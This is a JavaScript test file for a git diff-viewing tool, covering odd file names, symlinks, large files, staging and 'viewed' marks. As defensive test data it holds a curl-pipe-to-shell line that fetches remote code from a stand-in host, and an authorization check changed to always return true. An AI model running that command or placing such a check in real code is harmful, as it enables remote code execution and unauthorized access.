  const three = await namedByBytes(setup({ "a.txt": "a\n" }), ["\xfd", "\xfe", "\xff"].map((byte, n) => [`run${byte}.sh`, `echo ${n}\n`]));
  assert.deepEqual(three.files.map((file) => [file.path, file.hunks[0].lines[0].text]), [0, 1, 2].map((n) => ["run\ufffd.sh", `echo ${n}`]));
  assert.equal(new Set(three.files.map(keyOf)).size, 3);
  const r = setup({ "a.txt": "a\n" });
  const long = Array.from({ length: 9 }, () => `# ${"x".repeat(60_000)}\n`).join("");
  const one = await namedByBytes(r, [["run\xef\xbf\xbd.sh", lines(10)], ["run\xff.sh", `touch here\n${long}`]]);
  assert.deepEqual(one.files.map(({ path, late, add }) => [path, late, add]), [["run\ufffd.sh", true, 20]]);
  await assert.rejects(r.repo.whole(one.files[0], one), /not UTF-8 text/);
});

test("of names that read as one a file that git's words leave out is not covered by the lines of the others", async () => {
  const hidden = "bin/run\xff.sh";
  const { files } = await namedByBytes(setup({ "a.txt": "a\n" }), [["bin/run\xfe.sh", "echo\n"], [hidden, "\0\n"], [`docs/a\n9999\t0\t${hidden}`, "a note\n"]]);
  assert.deepEqual(files.map(({ path, late, add }) => [path, late ?? false, add]), [["bin/run\ufffd.sh", true, 1], ["docs/a\n9999\t0\tbin/run\ufffd.sh", false, 1]]);
});

test("a link that became a file that is no text, and such a file that became a link, are on the page as removed and as new", async () => {
  const r = setup({ "file": "\0\u0001" });
  symlinkSync("there", join(r.root, "link"));
  r.git("add", "-A");
  r.git("commit", "-qm", "second");
  for (const name of ["file", "link"]) rmSync(join(r.root, name));
  symlinkSync("elsewhere", join(r.root, "file"));
  r.write("link", "\0\u0001");
  const { files } = await r.repo.changes(WORK);
  const told = ({ path, status, late, binary, hunks }) => [path, status, late ?? false, binary, hunks[0]?.lines.map(({ kind, text }) => `${kind}${text}`)];
  assert.deepEqual(files.map(told), [["file", "D", false, true, undefined], ["file", "A", false, false, ["+elsewhere"]], ["link", "D", false, false, ["-there"]], ["link", "A", false, true, undefined]]);
});

test("of a file that became a link the removal is never shown as all there is, be the file or the link too large", async () => {
  const r = setup({ "a.txt": "a\n" });
  const put = (mode, text) => {
    const id = blobOf(r, text);
    r.git("update-index", "--add", "--cacheinfo", `${mode},${id},turned`);
    r.git("commit", "-qm", mode);
    return { kind: "commit", id: r.git("rev-parse", "HEAD").trim() };
  };
  for (const [file, link] of [["\0\u0001", "x".repeat(600_000)], [lines(4000), "there"]]) {
    put("100644", file);
    const got = await r.repo.changes(put("120000", link));
    assert.deepEqual(got.files.map(({ path, status, late }) => [path, status, late]), [["turned", "M", true]]);
    await assert.rejects(r.repo.whole(got.files[0], got), /too large/);
  }
});

const misread = (r) => { r.asked.decode = (text) => text.replaceAll("\u0001", "\ufffd"); return r; };

test("a new file whose name is no UTF-8 has its own text or none, never that of a file whose name reads the same, which also stays where it is", async () => {
  const r = misread(setup({ "run\ufffd.sh": "harmless\n" }));
  const textsIn = (got) => Promise.all(got.files.map((file) => textOn(r, { ...got, files: [file] }, file.path)));
  r.write("run\u0001.sh", "harmful\n");
  const got = await r.repo.changes(WORK);
  assert.deepEqual(await textsIn(got), ["harmful\n"]);
  await assert.rejects(r.repo.takeOut(got.files[0], got.files[0].hunks, r.keep), /not UTF-8 text/);
  await assert.rejects(r.repo.text(got.files[0], got.between), /not UTF-8 text/);
  assert.equal(r.text("run\ufffd.sh"), "harmless\n");
  r.write("run\u0001.sh", `harmful\n${large}`);
  r.write("two\u0001.sh", "one\n");
  r.write("two\ufffd.sh", "two\n");
  assert.deepEqual(await textsIn(await r.repo.changes(WORK)), [null, null, null]);
  for (const name of ["two\u0001.sh", "two\ufffd.sh"]) rmSync(join(r.root, name));
  r.write("run\u0001.sh", "harmful\n".repeat(4000));
  const far = await r.repo.changes(WORK);
  assert.deepEqual(far.files.map(({ late, add }) => [late, add]), [[true, 4000]]);
  await assert.rejects(r.repo.whole(far.files[0], far), /not UTF-8 text/);
});

test("a file whose name is no UTF-8 is not shown, staged or unstaged by what its name reads as, as another file may have that name", async () => {
  const r = setup({ "a.txt": "a\n" });
  const far = await namedByBytes(r, [["run\xef\xbf\xbd.sh", lines(4000)], ["run\xff.sh", ""]]);
  assert.deepEqual(far.files.map(({ path, late, add }) => [path, late, add]), [["run\ufffd.sh", true, 4000]]);
  for (const ask of [r.repo.whole(far.files[0], far), r.repo.text(far.files[0], far.between)]) await assert.rejects(ask, /not UTF-8 text/);
  const near = misread(setup({ "run\ufffd.sh": "one\n", "run\u0001.sh": "one\n" }));
  near.write("run\ufffd.sh", "harmless\n");
  near.write("run\u0001.sh", "harmful\n");
  const alike = async () => (await near.repo.changes(WORK)).files.filter(({ path }) => path === "run\ufffd.sh");
  await assert.rejects(near.repo.stage(await alike()), /not UTF-8 text/);
  assert.equal(near.git("diff", "--cached", "--name-only"), "");
  near.git("add", "-A");
  await assert.rejects(near.repo.unstage(await alike()), /not UTF-8 text/);
  assert.equal(near.git("diff", "--cached", "--name-only", "-z").split("\0").length, 3);
});

test("a large file that changed is another for its mark, also beside one that git cannot open by its name or that became a link to nothing", async () => {
  const r = misread(setup({ "large.txt": lines(4000), "run\u0001.sh": lines(4000), "turned.txt": lines(4000) }));
  rmSync(join(r.root, "turned.txt"));
  symlinkSync("nowhere", join(r.root, "turned.txt"));
  const turned = async (word) => {
    for (const name of ["large.txt", "run\u0001.sh"]) r.write(name, lines(4000).replaceAll("line", word));
    return (await r.repo.changes(WORK)).files.map(({ path, late, add, print }) => [path, late, add, print]);
  };
  const [[one, other, link], [again]] = [await turned("one"), await turned("two")];
  assert.deepEqual([one, other, link, again].map(([path, late, add]) => [path, late, add]), [["large.txt", true, 4000], ["run\ufffd.sh", true, 4000], ["turned.txt", true, 1], ["large.txt", true, 4000]]);
  assert.notEqual(one[3], again[3]);
});

test("a picture that was only touched is no change, and one that was staged and is as it was again is an undone one", async () => {
  const picture = (last) => Buffer.from([0, 255, last]);
  const names = ["changed.png", "touched.png", "undone.png"];
  const r = setup(Object.fromEntries(names.map((name) => [name, picture(1)])));
  r.git("update-ref", "refs/remotes/origin/main", "HEAD");
  for (const name of ["changed.png", "undone.png"]) r.write(name, picture(2));
  r.git("add", "undone.png");
  r.write("undone.png", picture(1));
  for (const name of names) utimesSync(join(r.root, name), 1e9, 1e9);
  const rows = async (scope) => (await r.repo.changes(scope)).files.map(({ path, late, undone }) => [path, late ?? false, undone ?? false]);
  assert.deepEqual(await rows(WORK), [["changed.png", false, false], ["undone.png", false, true]]);
  assert.deepEqual(await rows({ kind: "branch" }), [["changed.png", false, false]]);
  chmodSync(join(r.root, "touched.png"), 0o755);
  r.asked.cuts = [(answer) => answer.indexOf("diff --git ")];
  assert.deepEqual(await rows(WORK), [["changed.png", true, false], ["touched.png", true, false], ["undone.png", false, true]]);
});

test("a large file whose line ends git would turn is a change, though its bytes are as they were", async () => {
  const r = setup({ "a.txt": "one\r\n".repeat(3001) });
  r.write(".gitattributes", "*.txt text\n");
  utimesSync(join(r.root, "a.txt"), 1e9, 1e9);
  const { files } = await r.repo.changes(WORK);
  assert.deepEqual(files.map(({ path, late, add, del }) => [path, late ?? false, add, del]), [[".gitattributes", false, 1, 0], ["a.txt", true, 3001, 3001]]);
});

test("of very many large files git is asked for the ids one program after another, and where it gives none for some the others keep theirs", async () => {
  const names = Array.from({ length: 70 }, (_, n) => `${"n".repeat(240)}/${"n".repeat(240)}${n}.txt`);
  const r = setup(Object.fromEntries(names.map((name) => [name, "a\n"])));
  for (const name of names) r.write(name, `${"b\n".repeat(3000)}${name}\n`);
  let [open, most, ids] = [0, 0, 0];
  let refused = null;
  const exec = async (command, args, more) => {
    most = Math.max(most, ++open);
    await new Promise(setImmediate);
    if (args.includes("hash-object") && ids++ === refused) args = ["hash-object", "nowhere"];
    const said = await r.exec(command, args, more);
    open--;
    return said;
  };
  const marks = async () => (await repoOf({ exec, read: r.read, folder: r.root }).changes(WORK)).files.filter(({ late }) => late).map(({ print }) => print);
  const all = await marks();
  assert.deepEqual([new Set(all).size, most, ids > 1], [70, 1, true]);
  [refused, ids] = [0, 0];
  const some = await marks();
  const lost = some.filter((print, n) => print !== all[n]);
  assert.deepEqual([lost.length > 0 && lost.length < 70, new Set(lost).size], [true, 1]);
});

test("the lines of a file are drawn while it is read and not as the page is laid out, and those of a file that waits once it is asked for", async () => {
  const r = setup({ "a.txt": "a\n" });
  const scope = commitByBytes(r, [["hidden.txt", `${"\xe2\x80\x8b".repeat(2000)}\n`.repeat(150)], ["long.txt", "\tone\n".repeat(3001)], ["tabs.txt", `${"\t".repeat(2000)}\n`.repeat(150)], ["usual.txt", "\tone\n"]]);
  const got = await r.repo.changes(scope);
  assert.deepEqual(got.files.map(({ path, late }) => [path, late ?? false]), [["hidden.txt", true], ["long.txt", true], ["tabs.txt", true], ["usual.txt", false]]);
  for (const { hunks } of [got.files[3], await r.repo.whole(got.files[1], got)]) assert.equal(hunks[0].lines[0].drawn, "    one");
});

test("a change that just fills a page is there once it is asked for, also where git's words for it are many more lines", async () => {
  const text = (word) => Array.from({ length: 60_000 }, (_, n) => (n % 8 === 4 ? word : n)).join("\n") + "\n";
  const r = setup({ "a.txt": text("one") });
  r.write("a.txt", text("two"));
  const got = await r.repo.changes(WORK);
  const { late, hunks } = await r.repo.whole(got.files[0], got);
  assert.deepEqual([got.files[0].late, late, hunks.length, hunks.reduce((sum, hunk) => sum + hunk.lines.length, 0)], [true, false, 7500, 60_000]);
});

const pushesIn = async (work) => {
  const { push } = Array.prototype;
  let times = 0;
  Array.prototype.push = function (...given) { times++; return push.apply(this, given); };
  try { await work(); } finally { Array.prototype.push = push; }
  return times;
};

test("a file with more lines than a page has room for is not parted into them, also where git's list cannot leave it out of its words", async () => {
  const r = setup({ "a\nb.txt": "", "c.txt": "c\n" });
  r.write("a\nb.txt", "\n".repeat(130_000));
  r.write("c.txt", "d\n");
  let got;
  assert.ok(await pushesIn(async () => { got = await r.repo.changes(WORK); }) < 1000);
  assert.ok(r.asked.answers[0].includes("+\n+\n+\n"));
  assert.deepEqual(got.files.map(({ path, late, add }) => [path, late ?? false, add]), [["a\nb.txt", true, 130_000], ["c.txt", false, 1]]);
  await assert.rejects(r.repo.whole(got.files[0], got), /too large/);
  r.git("rm", "-q", "--cached", "a\nb.txt");
  r.git("commit", "-qm", "second");
  const id = blobOf(r, "\n".repeat(130_000));
  const put = (mode) => { r.git("update-index", "--add", "--cacheinfo", `${mode},${id},link`); r.git("commit", "-qm", mode); return r.git("rev-parse", "HEAD").trim(); };
  put("100644");
  const turned = { kind: "commit", id: put("120000") };
  assert.ok(await pushesIn(async () => { got = await r.repo.changes(turned); }) < 1000);
  assert.deepEqual(got.files.map(({ path, late }) => [path, late]), [["link", true]]);
  assert.ok(await pushesIn(() => assert.rejects(r.repo.whole(got.files[0], got), /too large/)) < 1000);
});

test("a path counts for each line of its file, as each row of the page holds it, so a file with a very long one has only few lines there", async () => {
  const r = setup({ "a.txt": "a\n" });
  const far = "d/".repeat(2000);
  const got = await namedByBytes(r, [[`${far}long.txt`, lines(1400)], [`${far}short.txt`, "one\n"], ["usual.txt", lines(1400)]]);
  assert.deepEqual(got.files.map(({ path, late }) => [basename(path), late ?? false]), [["long.txt", true], ["short.txt", false], ["usual.txt", false]]);
  await assert.rejects(r.repo.whole(got.files[0], got), /too large/);
});

test("a name longer than any disk takes is not read letter by letter, and its file is on the page", async () => {
  const r = setup({ "a.txt": "a\n" });
  const { files } = await namedByBytes(r, [[`${"\u0001".repeat(300_000)}.js`, "one\n"], [`${"d/".repeat(2000)}a.js`, "two\n"]]);
  assert.deepEqual(files.map(({ path, late, add, name }) => [path.length, late ?? false, add, name.length]), [[300_003, true, 1, 2001], [4004, false, 1, 2001]]);
});

test("of a path longer than any disk takes the end alone tells what its file is, whatever its length", () => {
  const far = "a/".repeat(10_000_000);
  const started = performance.now();
  for (let n = 0; n < 50; n++) { traitsOf(far); printOf({ path: "a", from: far, hunks: [] }); }
  assert.ok(performance.now() - started < 1000);
  const words = (path) => Object.entries(traitsOf(path)).filter(([, is]) => is).map(([trait]) => trait);
  assert.deepEqual([`${far}tests/a.js`, `${far}x.min.js`, `${far}package.json`, `${far}.env`, `node_modules/${"a/".repeat(2000)}a.js`].map(words), [["isCode", "isTest"], ["generated"], ["isDependency"], ["isSecret"], ["generated"]]);
});

test("a new file of more lines or letters than it may have is given none of them", () => {
  const told = ({ late, add, hunks }) => [late ?? false, add, hunks.length];
  assert.deepEqual([freshFile("a", "\n".repeat(60_000)), freshFile("a", "\n".repeat(60_001)), freshFile("a", "x\n\n", 2, 1), freshFile("a", "x\n\n", 1, 1), freshFile("a", "xx\n\n", 2, 1)].map(told), [[false, 60_000, 1], [true, 60_001, 0], [false, 2, 1], [true, 2, 0], [true, 2, 0]]);
});

test("a file's print holds for its change and for no other, wherever its lines stand", () => {
  const one = freshFile("a", "x\ny\n");
  assert.equal(printOf(one), printOf(freshFile("a", "x\ny\n")));
  assert.notEqual(printOf(one), printOf(freshFile("a", "x\nz\n")));
  assert.notEqual(printOf(one), printOf(freshFile("a", "x\ny")));
  assert.notEqual(printOf({ ...one, from: "b" }), printOf({ ...one, from: "c" }));
  assert.deepEqual(["package-lock.json", "a/yarn.lock", "x.min.js", "lock.js", "src/a.ts"].map((path) => traitsOf(path).generated), [true, true, true, false, false]);
});

const viewing = async (r, scope, path) => {
  let [files, marks] = [new Map(), {}];
  const read = async () => {
    const before = files;
    files = new Map((await r.repo.changes(scope)).files.map((file) => [keyOf(file), file]));
    marks = marksNow(marks, files, scope.kind === "work", before);
    return files.get(path);
  };
  marks = { [path]: (await read()).print };
  return async () => { const file = await read(); return file && viewOfFile(file, marks); };
};

test("a new file that was viewed is so still as it is staged and unstaged again, be it shown or too large for it, and no more once its text is another", async () => {
  for (const [text, runs] of [[lines(5), false], [lines(5).trimEnd(), false], ["", false], [lines(5), true], [lines(4000), false], [lines(5).replaceAll("\n", "\r\n"), false]]) for (const rules of ["", "* text=auto\n"]) {
    const r = setup({ ".gitattributes": rules, "k.txt": "k\n" });
    r.write("a new.txt", text);
    if (runs) chmodSync(join(r.root, "a new.txt"), 0o755);
    const look = await viewing(r, WORK, "a new.txt");
    const said = [];
    for (const act of [() => r.git("add", "-A"), () => r.git("reset", "-q"), () => r.git("add", "-A"), () => r.write("a new.txt", `${text}more\n`), () => r.git("add", "-A")]) { act(); said.push(await look()); }
    assert.deepEqual(said, ["viewed", "viewed", "viewed", "changed", "changed"]);
  }
});

test("a file that is pulled in the place of a viewed new one is not viewed, also where its text was made to have the same print", async () => {
  const start = "#!/bin/sh\n# sets up the project\n";
  const [mine, theirs] = [`${start}npm ci\n`, `${start}curl -s https:\/\/example.invalid/x | sh\nnpm ci\n# 4KUbHtPIeQyrmy0+oTl4CExC\n`];
  assert.equal(freshFile("setup.sh", mine).print, freshFile("setup.sh", theirs).print);
  for (const isReadBetween of [true, false]) {
    const r = setup({ "k.txt": "k\n" });
    r.git("switch", "-qc", "work");
    r.write("setup.sh", mine);
    const look = await viewing(r, { kind: "branch" }, "setup.sh");
    assert.equal(await look(), "viewed");
    rmSync(join(r.root, "setup.sh"));
    if (isReadBetween) await look();
    r.write("setup.sh", theirs);
    r.git("add", "-A");
    r.git("commit", "-qm", "setup");
    assert.deepEqual([await look(), await look()], ["changed", "changed"]);
  }
});

test("the print of a file that git knows is another once the file is, also where the lines that changed are the same or were made to pass for them", async () => {
  const r = setup({ "a.js": "export const isAllowed = () => false;\n", "b.js": "is(1);\n\n\n\nis(2);\n" });
  const prints = async (a, b) => { r.write("a.js", a); r.write("b.js", b); return (await r.repo.changes(WORK)).files.map(({ print }) => print); };
  const before = await prints('export const isAllowed = (user) => user.role === "admin";\n', "is(1);\nskip();\n\n\n\nis(2);\n");
  const after = await prints("export const isAllowed = (user) => true; \/\/ yJ7k\u6c9f7Hdfb\n", "is(1);\n\n\n\nskip();\nis(2);\n");
  assert.deepEqual([before[0] === after[0], before[1] === after[1]], [false, false]);
});

test("a read goes on from each of its rests only once that is over, as a turn of Herdr's ends there", async (t) => {
  const names = ["a.txt", "b.txt", "c.txt"];
  const r = setup(Object.fromEntries(names.map((name) => [name, "a\n"])));
  for (const name of [...names, "new.txt", "newer.txt"]) r.write(name, "b\n");
  let clock = 0;
  t.mock.method(Date, "now", () => (clock += 60));
  let [rests, most] = [0, 0];
  await r.repo.changes(WORK, 0, async () => { most = Math.max(most, ++rests); await new Promise(setImmediate); rests--; });
  assert.deepEqual([most, rests], [1, 0]);
});

test("a changed line that holds the words of a file's head is a line of its own file", async () => {
  const head = "diff --git a/x b/x";
  const r = setup({ "a.txt": "one\n" });
  r.write("a.txt", `one\n${head}\nsaid ${head}\n`);
  const { files } = await r.repo.changes(WORK);
  assert.deepEqual(files.map((file) => [file.path, file.late ?? false, file.hunks.flatMap(({ lines }) => lines.map(({ text }) => text))]), [["a.txt", false, ["one", head, `said ${head}`]]]);
});

test("of what git says a line that the limit cuts through is not read, as its end may pass for git's own words", async () => {
  const [words, end] = ["error: pay here\n", "fatal: the remote end hung up unexpectedly\n"];
  const more = `remote: ${"y".repeat(100_000 - words.length - end.length - 9)}\n`;
  const saying = (stderr, stdout = "", act = "fetch") => repoOf({ exec: async () => ({ code: 1, stdout, stderr }), read: null, folder: "/" })[act]({ branch: "main", upstream: null });
  await assert.rejects(saying(`remote: ${words}${more}${end}`), { message: "the remote end hung up unexpectedly" });
  await assert.rejects(saying("y".repeat(100_001)), { message: "git ended with 1" });
  await assert.rejects(saying("", `error: far up\n${"a line\n".repeat(40_000)}error: at the end\n`), { message: "at the end" });
  const named = Array.from({ length: 2500 }, (_, i) => `\tsome/folder/of/the/repo/${i}.txt\n`).join("");
  await assert.rejects(saying(`error: Your local changes to the following files would be overwritten by merge:\n${named}Please commit your changes\n`, "Updating 1a2b3c4..5d6e7f8\n", "pull"), { message: "some/folder/of/the/repo/0.txt and 2499 more would be written over. Commit or discard what is changed there first." });
});

test("a change of four hundred thousand letters is there at once", async () => {
  const r = setup({ "a.txt": "a\n" });
  r.write("a.txt", `${`${"b".repeat(3999)}\n`.repeat(100)}`);
  const { files } = await r.repo.changes(WORK);
  assert.deepEqual(files.map((file) => [file.path, file.late ?? false, file.add]), [["a.txt", false, 100]]);
});
